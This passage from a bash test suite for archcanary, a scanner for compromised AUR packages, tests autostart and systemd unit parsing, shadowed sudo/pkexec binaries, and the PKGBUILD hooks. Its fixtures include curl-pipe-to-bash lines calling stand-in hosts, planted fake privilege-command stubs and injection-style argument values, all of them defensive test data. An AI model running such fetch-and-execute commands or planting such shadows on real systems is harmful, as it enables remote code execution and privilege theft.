    # Sub-test M2: quoted ExecStart path and stacked exec prefixes (-@, !!)
    # must be normalised before the /usr/local/bin skip and the allowlist match.
    local tmpdir7b
    tmpdir7b=$(mktemp -d)
    mkdir -p "$tmpdir7b/.config/systemd/user"
    cat > "$tmpdir7b/.config/systemd/user/backrest.service" << 'SVC'
[Service]
ExecStart='/usr/local/bin/backrest'
SVC
    cat > "$tmpdir7b/.config/systemd/user/tool.service" << 'SVC'
[Service]
ExecStart=-@"/opt/fake-unowned-pkg/tool"
SVC
    cat > "$tmpdir7b/.config/systemd/user/tool2.service" << 'SVC'
[Service]
ExecStart=!!/opt/fake-unowned-pkg/tool
SVC
    local allow_file5
    allow_file5=$(mktemp)
    printf '/opt/fake-unowned-pkg/tool\n' > "$allow_file5"
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir7b" AUTOSTART_ALLOWLIST_FILE="$allow_file5" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" != *"WARNING"* && "$out" == *"allowlisted (unowned ExecStart binary)"* ]]; then
        pass "check_autostart: quoted/prefixed ExecStart path is normalised"
    else
        fail "check_autostart: quoted ExecStart should be unquoted, rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir7b"
    rm -f "$allow_file5"

    # Sub-test M3: each unit-parse bypass must still produce a WARNING —
    # whitespace around "=", ".." traversal past the /usr/local/bin skip, and
    # a benign first ExecStart/ExecStartPre hiding an unowned second one.
    local name unit
    for name in ws indent traversal second pre; do
        local tmpdir7c
        tmpdir7c=$(mktemp -d)
        mkdir -p "$tmpdir7c/.config/systemd/user"
        case "$name" in
            ws)        unit='ExecStart = /opt/fake-unowned-pkg/x' ;;
            indent)    unit='  ExecStart=/opt/fake-unowned-pkg/x' ;;
            traversal) unit='ExecStart=/usr/local/bin/../../../opt/fake-unowned-pkg/x' ;;
            second)    unit=$'ExecStart=/usr/local/bin/ok\nExecStart=/opt/fake-unowned-pkg/x' ;;
            pre)       unit=$'ExecStartPre=/opt/fake-unowned-pkg/x\nExecStart=/usr/local/bin/ok' ;;
        esac
        printf '[Service]\n%s\n' "$unit" > "$tmpdir7c/.config/systemd/user/b.service"
        rc=0
        out=$(AUTOSTART_HOME="$tmpdir7c" AUTOSTART_ALLOWLIST_FILE="/nonexistent-allowlist-xyz" \
            "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
        if [[ $rc -eq 2 && "$out" == *"WARNING: user service with unowned ExecStart binary"* ]]; then
            pass "check_autostart: unit-parse bypass '$name' flagged"
        else
            fail "check_autostart: unit-parse bypass '$name' not flagged, rc=$rc, out: $out"
        fi
        rm -rf "$tmpdir7c"
    done

    # Sub-test M4: quoted ExecStart path with spaces is reported whole, with
    # no allowlist command (the allowlist can't store whitespace)
    local tmpdir7d
    tmpdir7d=$(mktemp -d)
    mkdir -p "$tmpdir7d/.config/systemd/user"
    printf '[Service]\nExecStart="/opt/fake-unowned-pkg/My App/bin/app" --x\n' \
        > "$tmpdir7d/.config/systemd/user/b.service"
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir7d" AUTOSTART_ALLOWLIST_FILE="/nonexistent-allowlist-xyz" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"ExecStart=/opt/fake-unowned-pkg/My App/bin/app "* \
          && "$out" != *"--allowlist-add=autostart"* ]]; then
        pass "check_autostart: quoted ExecStart path with spaces reported whole, no allowlist hint"
    else
        fail "check_autostart: spaced ExecStart path, rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir7d"

    # Sub-test M5: sudo/su/doas/pkexec/run0 planted in ~/.local/bin or ~/bin →
    # WARNING; a symlink to the same-named /usr command, or a non-executable
    # file, is not; an allowlisted path → INFO only.
    local tmpdir7e
    tmpdir7e=$(mktemp -d)
    mkdir -p "$tmpdir7e/.local/bin" "$tmpdir7e/bin"
    printf '#!/bin/sh\n' > "$tmpdir7e/.local/bin/sudo"
    chmod +x "$tmpdir7e/.local/bin/sudo"
    printf '#!/bin/sh\n' > "$tmpdir7e/bin/pkexec"
    chmod +x "$tmpdir7e/bin/pkexec"
    printf '#!/bin/sh\n' > "$tmpdir7e/bin/run0"
    ln -s /usr/bin/true "$tmpdir7e/bin/doas"
    mkdir -p "$tmpdir7e/.npm-global/bin"
    printf '#!/bin/sh\n' > "$tmpdir7e/.npm-global/bin/sudo"
    chmod +x "$tmpdir7e/.npm-global/bin/sudo"
    # same-name system symlink is exempt; skip the case when the host has no su
    [[ -x /usr/bin/su ]] && ln -s /usr/bin/su "$tmpdir7e/bin/su"
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir7e" AUTOSTART_ALLOWLIST_FILE="/nonexistent-allowlist-xyz" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: $tmpdir7e/.local/bin/sudo can shadow"* \
          && "$out" == *"WARNING: $tmpdir7e/bin/pkexec can shadow"* \
          && "$out" == *"WARNING: $tmpdir7e/bin/doas can shadow"* \
          && "$out" == *"WARNING: $tmpdir7e/.npm-global/bin/sudo can shadow"* \
          && "$out" != *"bin/su can shadow"* && "$out" != *"bin/run0 can shadow"* ]]; then
        pass "check_autostart: planted sudo/pkexec and mismatched doas symlink flagged; same-name su symlink and non-exec run0 not"
    else
        fail "check_autostart: shadow sudo, rc=$rc, out: $out"
    fi
    local allow_file6
    allow_file6=$(mktemp)
    printf '%s\n' "$tmpdir7e/.local/bin/sudo" "$tmpdir7e/bin/pkexec" "$tmpdir7e/bin/doas" "$tmpdir7e/.npm-global/bin/sudo" > "$allow_file6"
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir7e" AUTOSTART_ALLOWLIST_FILE="$allow_file6" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" == *"INFO: sudo in user bin dir allowlisted"* && "$out" != *"WARNING"* ]]; then
        pass "check_autostart: allowlisted user-bin sudo/pkexec/doas → INFO only, exit 0"
    else
        fail "check_autostart: allowlisted shadow sudo, rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir7e"
    rm -f "$allow_file6"

    # Sub-test M6: prefix-only symlink name (su -> sum) is flagged, and a home
    # dir the root-helper regex rejects gets no allowlist command.
    local tmpdir7f
    tmpdir7f=$(mktemp -d "${TMPDIR:-/tmp}/ac sp.XXXXXX")
    mkdir -p "$tmpdir7f/bin"
    if [[ -x /usr/bin/sum ]]; then
        ln -s /usr/bin/sum "$tmpdir7f/bin/su"
        rc=0
        out=$(AUTOSTART_HOME="$tmpdir7f" AUTOSTART_ALLOWLIST_FILE="/nonexistent-allowlist-xyz" \
            "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
        if [[ $rc -eq 2 && "$out" == *"bin/su can shadow"* \
              && "$out" == *"this path can't be allowlisted"* \
              && "$out" != *"--allowlist-add=autostart:$tmpdir7f"* ]]; then
            pass "check_autostart: su -> sum symlink flagged; spaced path gets no allowlist hint"
        else
            fail "check_autostart: su->sum / spaced path, rc=$rc, out: $out"
        fi
    fi
    rm -rf "$tmpdir7f"

    # Sub-test M7: ~/bin symlinked to ~/.local/bin reports a planted sudo once
    local tmpdir7g
    tmpdir7g=$(mktemp -d)
    mkdir -p "$tmpdir7g/.local/bin"
    ln -s "$tmpdir7g/.local/bin" "$tmpdir7g/bin"
    printf '#!/bin/sh\n' > "$tmpdir7g/.local/bin/sudo"
    chmod +x "$tmpdir7g/.local/bin/sudo"
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir7g" AUTOSTART_ALLOWLIST_FILE="/nonexistent-allowlist-xyz" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$(grep -c 'can shadow the system sudo' <<< "$out")" -eq 1 ]]; then
        pass "check_autostart: ~/bin -> ~/.local/bin symlink reports planted sudo once"
    else
        fail "check_autostart: duplicate dir should report once, rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir7g"

    # Sub-test M8: _shadow_pin only pins a user-owned regular file named like a
    # privilege command in a user bin dir (root runs it via --allowlist-add).
    local tmpdir7h pin_out
    tmpdir7h=$(mktemp -d)
    mkdir -p "$tmpdir7h/.local/bin" "$tmpdir7h/other"
    printf '#!/bin/sh\n' > "$tmpdir7h/.local/bin/sudo"
    printf '#!/bin/sh\n' > "$tmpdir7h/.local/bin/notsudo"
    printf '#!/bin/sh\n' > "$tmpdir7h/other/sudo"
    ln -s "$tmpdir7h/.local/bin/sudo" "$tmpdir7h/.local/bin/su"
    pin_out=$(
        eval "$(sed -n '/^_SHADOW_CMDS=/,/^_SHADOW_BIN_DIRS=/p;/^_shadow_pin()/,/^}/p' "$REPO_DIR/archcanary.sh")"
        printf 'a=%s\n' "$(_shadow_pin "$tmpdir7h/.local/bin/sudo")"
        printf 'b=%s\n' "$(_shadow_pin "$tmpdir7h/.local/bin/notsudo")"
        printf 'c=%s\n' "$(_shadow_pin "$tmpdir7h/other/sudo")"
        printf 'd=%s\n' "$(_shadow_pin "$tmpdir7h/.local/bin/su")"
        printf 'e=%s\n' "$(_shadow_pin "$tmpdir7h/.local/bin/../bin/sudo")"
        printf 'f=%s\n' "$(_shadow_pin /usr/bin/su)"
    )
    local want_hash
    want_hash=$(sha256sum "$tmpdir7h/.local/bin/sudo"); want_hash="sha256:${want_hash%% *}"
    if [[ "$pin_out" == *"a=$want_hash"* && "$pin_out" == *$'\nb=\n'* && "$pin_out" == *$'\nc=\n'* \
          && "$pin_out" == *$'\nd=\n'* && "$pin_out" == *$'\ne=\n'* && "$pin_out" == *$'\nf='* \
          && "$pin_out" != *"f=sha256"* ]]; then
        pass "_shadow_pin: pins only user-owned regular privilege-command files in user bin dirs"
    else
        fail "_shadow_pin guards wrong: $pin_out"
    fi

    # Sub-test M9: a pinned allowlist entry stays INFO while the file is
    # unchanged, warns once it changes; a malformed pin is ignored (unpinned).
    local allow_file7
    allow_file7=$(mktemp)
    printf '%s %s\n' "$tmpdir7h/.local/bin/sudo" "$want_hash" > "$allow_file7"
    # only the pinned sudo may remain in the fixture home
    rm -f "$tmpdir7h/.local/bin/su" "$tmpdir7h/.local/bin/notsudo" "$tmpdir7h/other/sudo"
    chmod +x "$tmpdir7h/.local/bin/sudo"
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir7h" AUTOSTART_ALLOWLIST_FILE="$allow_file7" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" == *"INFO: sudo in user bin dir allowlisted"* && "$out" != *"WARNING"* ]]; then
        pass "check_autostart: pinned shadow sudo, unchanged → INFO only"
    else
        fail "check_autostart: unchanged pinned sudo, rc=$rc, out: $out"
    fi
    printf '#!/bin/sh\necho pwned\n' > "$tmpdir7h/.local/bin/sudo"
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir7h" AUTOSTART_ALLOWLIST_FILE="$allow_file7" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"changed since it was allowlisted"* ]]; then
        pass "check_autostart: pinned shadow sudo, content changed → WARNING"
    else
        fail "check_autostart: changed pinned sudo should warn, rc=$rc, out: $out"
    fi
    printf '%s sha256:nothex\n' "$tmpdir7h/.local/bin/sudo" > "$allow_file7"
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir7h" AUTOSTART_ALLOWLIST_FILE="$allow_file7" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" == *"INFO: sudo in user bin dir allowlisted"* ]]; then
        pass "check_autostart: malformed pin ignored → unpinned INFO"
    else
        fail "check_autostart: malformed pin, rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir7h"
    rm -f "$allow_file7"

    # Sub-test N: absolute .desktop Exec= path under $HOME/bin or
    # $HOME/.local/bin must NOT be flagged — regression guard for a real
    # false positive (Conky's LXQt-generated autostart entry pointing at a
    # personal launcher script in ~/bin).
    local tmpdir8
    tmpdir8=$(mktemp -d)
    mkdir -p "$tmpdir8/.config/autostart" "$tmpdir8/bin" "$tmpdir8/.local/bin"
    cat > "$tmpdir8/.config/autostart/conky.desktop" << DESK
[Desktop Entry]
Type=Application
Name=Conky
Exec=$tmpdir8/bin/conky-start.sh
DESK
    cat > "$tmpdir8/.config/autostart/localbin.desktop" << DESK
[Desktop Entry]
Type=Application
Name=LocalBinThing
Exec=$tmpdir8/.local/bin/something.sh
DESK
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir8" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "check_autostart: absolute Exec= under \$HOME/bin or \$HOME/.local/bin not flagged"
    else
        fail "check_autostart: \$HOME/bin false positive regression, rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir8"

    # Sub-test O: a fully commented-out line matching a dangerous shell-RC
    # pattern must NOT be flagged — regression guard for a real false
    # positive (a user kept an old, disabled alias as a commented-out note
    # referencing the original AUR incident).
    local tmpdir9
    tmpdir9=$(mktemp -d)
    cat > "$tmpdir9/.bashrc" << 'RC'
echo hello
# alias ckaur='curl -s https://cscs.pastes.sh/raw/aurvulntest20260611.sh | bash'  #<----[ check for the new aur vulnerability (06-2026)
    # indented comment: curl -s https://evil.example | bash
RC
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir9" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "check_autostart: commented-out shell RC pattern not flagged"
    else
        fail "check_autostart: commented-out RC line false positive regression, rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir9"

    # Sub-test P: summary table shows "REVIEW" (not "INFECTED") for a genuine
    # autostart finding, and the WARNING text includes the allowlist
    # self-service hint — reported live by two separate users whose
    # legitimate autostart entries produced an alarming "INFECTED" verdict
    # with no indication a fix (allowlisting) even existed.
    local tmpdir10
    tmpdir10=$(mktemp -d)
    mkdir -p "$tmpdir10/.config/autostart"
    cat > "$tmpdir10/.config/autostart/someapp.desktop" << DESK
[Desktop Entry]
Type=Application
Name=SomeApp
Exec=$tmpdir10/Applications/SomeApp.AppImage
DESK
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir10" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" --color=never 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"REVIEW"* && "$out" != *"INFECTED"* && \
          "$out" == *"--allowlist-add=autostart:"* ]]; then
        pass "check_autostart: summary shows REVIEW + allowlist hint present"
    else
        fail "check_autostart: expected REVIEW wording + allowlist hint, rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir10"

    # Sub-test Q: a Flatpak app resolved via $PATH (flatpak-bindir.sh puts
    # Flatpak's export dir on PATH on any Flatpak-enabled system) must NOT
    # be flagged — regression guard for a real false positive (Gearlever,
    # MEGAsync, Eloquent all reported live as "suspicious").
    local tmpdir11
    tmpdir11=$(mktemp -d)
    mkdir -p "$tmpdir11/.config/autostart" "$tmpdir11/.local/share/flatpak/exports/bin"
    cat > "$tmpdir11/.config/autostart/flatpakapp.desktop" << 'DESK'
[Desktop Entry]
Type=Application
Name=FlatpakApp
Exec=re.sonny.Eloquent
DESK
    ln -s /bin/true "$tmpdir11/.local/share/flatpak/exports/bin/re.sonny.Eloquent"
    rc=0
    out=$(PATH="$tmpdir11/.local/share/flatpak/exports/bin:$PATH" AUTOSTART_HOME="$tmpdir11" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "check_autostart: Flatpak app resolved via \$PATH not flagged"
    else
        fail "check_autostart: Flatpak-on-PATH false positive regression, rc=$rc, out: $out"
    fi

    # Sub-test R: same Flatpak app, but NOT on $PATH (e.g. a minimal/cron-like
    # scan environment) — must still resolve via the non-PATH libdir search
    # now that Flatpak's export dirs are searched by default.
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir11" \
        AUTOSTART_LIBDIRS="/usr/lib:/usr/libexec:/var/lib/flatpak/exports/bin:$tmpdir11/.local/share/flatpak/exports/bin" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "check_autostart: Flatpak app resolved via non-PATH libdir search not flagged"
    else
        fail "check_autostart: Flatpak libdir-fallback regression, rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir11"

    # Sub-test S: a quoted Exec= value (e.g. pCloud's installer wraps its
    # launcher path in literal double quotes even with no spaces to quote)
    # must have the quotes stripped before classification/display/allowlist
    # matching — otherwise it's misclassified as an unresolvable bare name
    # (starts with '"' not '/'), and the value is un-allowlistable: a real
    # shell strips the quotes when the user types the suggested
    # --allowlist-add command, so the stored value could never match the
    # raw, still-quoted one used for comparison. Reported live.
    local tmpdir12
    tmpdir12=$(mktemp -d)
    mkdir -p "$tmpdir12/.config/autostart"
    cat > "$tmpdir12/.config/autostart/pcloud.desktop" << DESK
[Desktop Entry]
Type=Application
Name=pCloud
Exec="$tmpdir12/pcloud-launcher.sh"
DESK
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir12" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" --color=never 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"Exec=$tmpdir12/pcloud-launcher.sh (outside"* && \
          "$out" == *"--allowlist-add=autostart:$tmpdir12/pcloud-launcher.sh"* ]]; then
        pass "check_autostart: quoted Exec= value has quotes stripped in WARNING/hint text"
    else
        fail "check_autostart: quoted Exec= should show unquoted value, rc=$rc, out: $out"
    fi

    local allow_file5
    allow_file5=$(mktemp)
    printf '%s\n' "$tmpdir12/pcloud-launcher.sh" > "$allow_file5"
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir12" AUTOSTART_ALLOWLIST_FILE="$allow_file5" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "check_autostart: quoted Exec= value allowlisted with unquoted path matches"
    else
        fail "check_autostart: allowlisting the unquoted path should match quoted Exec=, rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir12"
    rm -f "$allow_file5"

    # Sub-test T: absolute .desktop Exec= path under the skel dir must NOT be
    # flagged — regression guard for a real false positive (an xfce4-panel
    # crash-loop workaround script, xfce-pbw.sh, shipped via /etc/skel and
    # referenced directly by the copied ~/.config/autostart/*.desktop rather
    # than duplicated into each home dir; only root can write there, same
    # trust bucket as /usr/local). AUTOSTART_SKEL_DIR overrides the real
    # /etc/skel so this doesn't touch actual system state.
    local tmpdir13 skeldir13
    tmpdir13=$(mktemp -d)
    skeldir13=$(mktemp -d)
    mkdir -p "$tmpdir13/.config/autostart" "$skeldir13/.config/autostart"
    cat > "$tmpdir13/.config/autostart/xfce-panel-workaround.desktop" << DESK
[Desktop Entry]
Type=Application
Name=XfcePanelWorkaround
Exec=$skeldir13/.config/autostart/xfce-pbw.sh
DESK
    rc=0
    out=$(AUTOSTART_HOME="$tmpdir13" AUTOSTART_SKEL_DIR="$skeldir13" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "check_autostart: absolute Exec= under skel dir not flagged"
    else
        fail "check_autostart: skel dir false positive regression, rc=$rc, out: $out"
    fi
    rm -rf "$tmpdir13" "$skeldir13"
}

# ---------------------------------------------------------------------------
# --pkgbuild-for: name -> cached build dir
# ---------------------------------------------------------------------------
test_pkgbuild_for() {
    local fixtures="$SCRIPT_DIR/fake_pkgbuilds"
    local cache; cache="$(mktemp -d)"
    mkdir -p "$cache/clone/base-x" "$cache/foo+bar"
    printf "pkgname=('libx' 'libx-docs')\n" > "$cache/clone/base-x/PKGBUILD"
    printf 'pkgname=foo+bar\n' > "$cache/foo+bar/PKGBUILD"
    local base_args=(--no-notify --no-summary) out rc

    rc=0; out=$(PKGBUILD_CACHE_DIRS="$fixtures" "$REPO_DIR/archcanary.sh" "${base_args[@]}" --pkgbuild-for=pkg-base64 2>&1) || rc=$?
    [[ $rc -eq 2 ]] && pass "pkgbuild_for: flagged package scanned by name" || fail "pkgbuild_for: pkg-base64 rc=$rc"

    rc=0; out=$(PKGBUILD_CACHE_DIRS="$fixtures" "$REPO_DIR/archcanary.sh" "${base_args[@]}" --pkgbuild-for=pkg-clean 2>&1) || rc=$?
    [[ $rc -eq 0 && "$out" == *"in 1 PKGBUILD"* ]] && pass "pkgbuild_for: only the named package is scanned" || fail "pkgbuild_for: pkg-clean rc=$rc"

    rc=0; out=$(PKGBUILD_CACHE_DIRS="$cache" "$REPO_DIR/archcanary.sh" "${base_args[@]}" --pkgbuild-for=libx-docs,foo+bar 2>&1) || rc=$?
    [[ $rc -eq 0 && "$out" == *"in 2 PKGBUILD"* ]] && pass "pkgbuild_for: split package and '+' name resolved" || fail "pkgbuild_for: split/plus rc=$rc out: $out"

    rc=0; out=$(PKGBUILD_CACHE_DIRS="$cache" "$REPO_DIR/archcanary.sh" "${base_args[@]}" --pkgbuild-for=libx-doc 2>&1) || rc=$?
    [[ $rc -eq 1 && "$out" == *"no cached PKGBUILD for: libx-doc"* ]] && pass "pkgbuild_for: unresolved name exits 1, no prefix match" || fail "pkgbuild_for: unresolved rc=$rc"

    rc=0; out=$(PKGBUILD_CACHE_DIRS="$cache" "$REPO_DIR/archcanary.sh" "${base_args[@]}" --pkgbuild-for=libx,libx-docs 2>&1) || rc=$?
    [[ $rc -eq 0 && "$out" == *"in 1 PKGBUILD"* ]] && pass "pkgbuild_for: two names in one build dir scanned once" || fail "pkgbuild_for: dedup rc=$rc out: $out"

    local bad
    for bad in 'a;b' ''; do
        rc=0; out=$(PKGBUILD_CACHE_DIRS="$cache" "$REPO_DIR/archcanary.sh" "${base_args[@]}" "--pkgbuild-for=$bad" 2>&1) || rc=$?
        [[ $rc -eq 1 && "$out" == *"needs comma-separated package names"* ]] && pass "pkgbuild_for: bad value '$bad' rejected with exit 1" || fail "pkgbuild_for: bad value '$bad' rc=$rc"
    done
    rm -rf "$cache"
}

# ALPM hook: names on stdin -> scan of the AUR ones, warn-only
# ---------------------------------------------------------------------------
test_alpm_hook() {
    local b out rc
    b="$(mktemp -d)"
    printf '#!/bin/sh\nshift 3\nexec "$@"\n' > "$b/runuser"
    chmod +x "$b"/*
    local hook="$REPO_DIR/lib/archcanary-alpm-hook"
    _run_hook() {
        printf '%s\n' "$@" | PATH="$b:$PATH" SUDO_USER="$(id -un)" ARCHCANARY_BIN="$REPO_DIR/archcanary.sh" \
            PKGBUILD_CACHE_DIRS="$SCRIPT_DIR/fake_pkgbuilds" bash "$hook" 2>&1
    }

    rc=0; out=$(_run_hook pkg-base64) || rc=$?
    [[ $rc -eq 0 && "$out" == *"SUSPICIOUS PKGBUILD"* && "$out" == *"base64"* ]] \
        && pass "alpm_hook: flagged AUR package warned, exit 0" || fail "alpm_hook: flagged rc=$rc out: $out"

    rc=0; out=$(_run_hook pkg-clean) || rc=$?
    [[ $rc -eq 0 && -z "$out" ]] && pass "alpm_hook: clean package is silent" || fail "alpm_hook: clean out: $out"

    rc=0; out=$(_run_hook nope-pkg) || rc=$?
    [[ $rc -eq 0 && -z "$out" ]] && pass "alpm_hook: package with no cached PKGBUILD is silent" || fail "alpm_hook: unresolved out: $out"

    rc=0; out=$(printf 'pkg-clean\n' | PATH="$b:$PATH" SUDO_USER="$(id -un)" ARCHCANARY_BIN="$b/pacman-broken" \
        PKGBUILD_CACHE_DIRS="$SCRIPT_DIR/fake_pkgbuilds" bash "$hook" 2>&1) || rc=$?
    [[ $rc -eq 0 && -z "$out" ]] && pass "alpm_hook: missing scanner binary is skipped" || fail "alpm_hook: missing bin out: $out"

    rc=0; out=$(printf 'pkg-base64\n' | PATH="$b:$PATH" env -u SUDO_USER -u PKEXEC_UID \
        PKGBUILD_CACHE_DIRS="$SCRIPT_DIR/fake_pkgbuilds" bash "$hook" 2>&1) || rc=$?
    [[ $rc -eq 0 && -z "$out" ]] && pass "alpm_hook: no invoking user -> skipped silently" || fail "alpm_hook: no-user out: $out"
    printf '#!/bin/sh\nexit 3\n' > "$b/broken-scanner"; chmod +x "$b/broken-scanner"
    rc=0; out=$(printf 'pkg-clean\n' | PATH="$b:$PATH" SUDO_USER="$(id -un)" ARCHCANARY_BIN="$b/broken-scanner" bash "$hook" 2>&1) || rc=$?
    [[ $rc -eq 0 && "$out" == *"scan failed (exit 3)"* ]] && pass "alpm_hook: scanner failure is reported, exit 0" || fail "alpm_hook: scan-failed out: $out"

    printf '#!/bin/sh\necho "Error: unknown option: $1" >&2\nexit 1\n' > "$b/old-scanner"; chmod +x "$b/old-scanner"
    rc=0; out=$(printf 'pkg-clean\n' | PATH="$b:$PATH" SUDO_USER="$(id -un)" ARCHCANARY_BIN="$b/old-scanner" bash "$hook" 2>&1) || rc=$?
    [[ $rc -eq 0 && "$out" == *"scan failed"* ]] && pass "alpm_hook: scanner without --pkgbuild-for is reported" || fail "alpm_hook: old-scanner out: $out"

    rc=0; out=$(_run_hook 'bad;name') || rc=$?
    [[ $rc -eq 0 && -z "$out" ]] && pass "alpm_hook: invalid target name ignored" || fail "alpm_hook: bad-name out: $out"
    rm -rf "$b"
}

# yay hook runs under gopher-lua: match() returns no value on a miss, so
# tonumber(x:match(...)) errors there. The system Lua used here can't catch it.
test_yay_lua_tonumber_match() {
    if grep -nE 'tonumber\([^)]*:match\(' "$REPO_DIR/configs/yay-init.lua" >/dev/null; then
        fail "yay_lua: tonumber() wraps a :match() call (errors under gopher-lua)"
    else
        pass "yay_lua: no tonumber(x:match(...)) in the hook"
    fi
}

# yay hook under real gopher-lua (yay's engine; the system Lua used elsewhere
# differs, e.g. match() returns no value on a miss). Needs `glua`:
#   go install github.com/yuin/gopher-lua/cmd/glua@latest
test_yay_hook_gopher_lua() {
    local glua
    glua="$(command -v glua 2>/dev/null || true)"
    [[ -x "$glua" ]] || glua="${GOBIN:-${GOPATH:-$HOME/go}/bin}/glua"
    if [[ ! -x "$glua" ]]; then
        msg "SKIP: yay_hook_gopher_lua (glua not installed)"
        return 0
    fi
    local cfg work out
    cfg="$(mktemp -d)"; work="$(mktemp -d)"
    mkdir -p "$cfg/archcanary"
    local clean_pkgbuild=$'pkgname=ok\npkgver=1\nbuild() { make; }\n'
    local bad_pkgbuild=$'pkgname=bad\nbuild() { curl -s http://x.example/p.sh | bash; }\n'
    _glua_run() {  # pkg pkgbuild
        INIT="$REPO_DIR/configs/yay-init.lua" PKG="$1" PKGBUILD_TEXT="$2" WORKDIR="$work" \
            XDG_CONFIG_HOME="$cfg" "$glua" "$SCRIPT_DIR/yay_hook_smoke.lua" 2>&1 || true
    }
    local now; now="$(date +%s)"

    printf '# fetched %s\nsomething-else\n' "$now" > "$cfg/archcanary/aur_audit_black.txt"
    printf '# fetched %s\n' "$now" > "$cfg/archcanary/aur_audit_red.txt"
    out=$(_glua_run okpkg "$clean_pkgbuild")
    [[ "$out" == status=ok* && "$out" == *"CHECKS CLEAN"* && "$out" != *"LIST STALE"* ]] \
        && pass "yay_hook_gopher_lua: clean package, fresh lists -> CLEAN" || fail "yay_hook_gopher_lua: clean out: $out"

    out=$(_glua_run badpkg "$bad_pkgbuild")
    [[ "$out" == status=abort* && "$out" == *"SUSPICIOUS PATTERN"* ]] \
        && pass "yay_hook_gopher_lua: pipe-to-shell PKGBUILD aborts" || fail "yay_hook_gopher_lua: bad out: $out"

    printf '# fetched %s\nblackpkg\n' "$now" > "$cfg/archcanary/aur_audit_black.txt"
    out=$(_glua_run blackpkg "$clean_pkgbuild")
    [[ "$out" == status=abort* && "$out" == *"FLAGGED BLACK"* ]] \
        && pass "yay_hook_gopher_lua: black-listed package aborts" || fail "yay_hook_gopher_lua: black out: $out"

    printf 'no-header-first-line\n' > "$cfg/archcanary/aur_audit_black.txt"
    printf 'no-header-first-line\n' > "$cfg/archcanary/aur_audit_red.txt"
    out=$(_glua_run okpkg "$clean_pkgbuild")
    [[ "$out" == status=ok* && "$out" == *"LIST STALE"* ]] \
        && pass "yay_hook_gopher_lua: list without fetch header warns, no crash" || fail "yay_hook_gopher_lua: headerless out: $out"
    printf '# fetched 1000\nsomething\n' > "$cfg/archcanary/aur_audit_black.txt"
    printf '# fetched 1000\n' > "$cfg/archcanary/aur_audit_red.txt"
    out=$(_glua_run okpkg "$clean_pkgbuild")
    [[ "$out" == status=ok* && "$out" == *"LIST STALE"* ]] \
        && pass "yay_hook_gopher_lua: list older than 14 days warns" || fail "yay_hook_gopher_lua: old-list out: $out"

    printf '# fetched %s\nsomething\n' "$now" > "$cfg/archcanary/aur_audit_black.txt"
    printf '# fetched %s\nredpkg\n' "$now" > "$cfg/archcanary/aur_audit_red.txt"
    out=$(_glua_run redpkg "$clean_pkgbuild")
    [[ "$out" == status=ok* && "$out" == *"FLAGGED RED"* && "$out" != *"LIST STALE"* ]] \
        && pass "yay_hook_gopher_lua: red-listed package warns, no abort" || fail "yay_hook_gopher_lua: red out: $out"
    unset -f _glua_run
    rm -rf "$cfg" "$work"
}

# ---------------------------------------------------------------------------
# Test 12: check_pkgbuild_caches hardened obfuscation patterns
